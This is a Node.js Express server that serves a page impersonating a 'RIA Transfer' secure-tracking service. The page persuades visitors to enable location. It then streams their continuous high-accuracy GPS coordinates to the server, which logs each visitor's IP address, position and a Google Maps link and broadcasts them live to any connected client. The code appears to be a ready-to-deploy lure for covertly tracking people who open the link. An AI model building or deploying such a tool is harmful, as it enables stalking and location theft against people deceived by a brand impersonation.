const express = require("express")
const http = require("http")
const { Server } = require("socket.io")
const cors = require("cors")

const app = express()

app.use(cors())
app.use(express.json())

const server = http.createServer(app)

const io = new Server(server, {
  cors: {
    origin: "*",
  },
})

const devices = {}

/**
 * PAGE PRINCIPALE
 */
app.get("/", (req, res) => {
  res.send(`
<!DOCTYPE html>
<html>
<head>
  <title>RIA - Suivi sécurisé</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0"/>

  <style>
    body {
      font-family: Arial;
      background: #f4f6f9;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
      margin: 0;
    }

    .card {
      width: 90%;
      max-width: 420px;
      background: white;
      border-radius: 18px;
      padding: 25px;
      box-shadow: 0 10px 30px rgba(0,0,0,0.1);
      animation: fadeIn 0.6s ease;
    }

    h1 {
      color: #ff6b00;
      margin-bottom: 10px;
    }

    .status {
      margin: 15px 0;
      color: #444;
    }

    #locBtn {
      width: 100%;
      padding: 16px;
      border: none;
      border-radius: 14px;
      background: linear-gradient(135deg, #ff6b00, #ff8f1f);
      color: white;
      font-size: 16px;
      font-weight: bold;
      cursor: pointer;
    }

    #locBtn:disabled {
      opacity: 0.7;
    }

    .modal {
      position: fixed;
      inset: 0;
      background: rgba(0,0,0,0.6);
      display: none;
      justify-content: center;
      align-items: center;
    }

    .modal-content {
      background: white;
      padding: 20px;
      border-radius: 16px;
      width: 90%;
      max-width: 350px;
      text-align: center;
    }

    .modal-content button {
      margin-top: 15px;
      padding: 12px;
      width: 100%;
      border: none;
      background: #ff6b00;
      color: white;
      border-radius: 10px;
      font-weight: bold;
    }

    @keyframes fadeIn {
      from {opacity:0; transform:translateY(20px)}
      to {opacity:1; transform:translateY(0)}
    }
  </style>
</head>

<body>

<div class="card">
  <h1>RIA Transfer</h1>

  <div class="status" id="status">
    Cliquez pour activer le suivi sécurisé
  </div>

  <button id="locBtn">Activer ma localisation</button>
</div>

<div class="modal" id="modal">
  <div class="modal-content">
    <h3>Localisation désactivée</h3>
    <p>Veuillez activer la localisation dans les paramètres de votre téléphone.</p>
    <button id="settingsBtn">Ouvrir paramètres</button>
  </div>
</div>

<script src="/socket.io/socket.io.js"></script>

<script>
  const socket = io()

  const btn = document.getElementById("locBtn")
  const status = document.getElementById("status")
  const modal = document.getElementById("modal")
  const settingsBtn = document.getElementById("settingsBtn")

  btn.onclick = () => {
    btn.disabled = true
    btn.innerText = "Activation..."

    startGPS()
  }

  function startGPS() {
    if (!navigator.geolocation) {
      showModal()
      return
    }

    navigator.geolocation.watchPosition(
      sendLocation,
      errorGPS,
      {
        enableHighAccuracy: true,
        maximumAge: 0,
        timeout: 5000
      }
    )
  }

  function sendLocation(pos) {
    status.innerText = "📡 Localisation active"

    fetch("/track", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({
        latitude: pos.coords.latitude,
        longitude: pos.coords.longitude,
        accuracy: pos.coords.accuracy
      })
    })

    btn.innerText = "Localisation activée"
  }

  function errorGPS(err) {
    console.log(err)
    btn.disabled = false
    btn.innerText = "Activer ma localisation"
    showModal()
  }

  function showModal() {
    modal.style.display = "flex"
  }

  settingsBtn.onclick = () => {
    // tentative Android (pas garanti)
    window.location.href = "app-settings:"
  }
</script>

</body>
</html>
  `)
})

/**
 * TRACK GPS
 */
app.post("/track", (req, res) => {
  const ip =
    req.headers["x-forwarded-for"]?.split(",")[0] ||
    req.socket.remoteAddress

  const data = {
    ip,
    latitude: req.body.latitude,
    longitude: req.body.longitude,
    accuracy: req.body.accuracy,
    time: new Date().toLocaleString()
  }

  devices[ip] = data

  console.clear()

  console.log("===================================")
  console.log("📍 NOUVELLE LOCALISATION")
  console.log("===================================")
  console.log("IP:", ip)
  console.log("Lat:", data.latitude)
  console.log("Lng:", data.longitude)
  console.log("Accuracy:", data.accuracy)
  console.log("Time:", data.time)
  console.log("Google Maps:")
  console.log(`https://maps.google.com/?q=${data.latitude},${data.longitude}`)
  console.log("===================================\n")

  io.emit("update", data)

  res.json({ ok: true })
})

/**
 * SOCKET
 */
io.on("connection", (socket) => {
  socket.emit("init", devices)
})

/**
 * START SERVER
 */
const PORT = process.env.PORT || 3000

server.listen(PORT, "0.0.0.0", () => {
  console.log("Server running on port", PORT)
})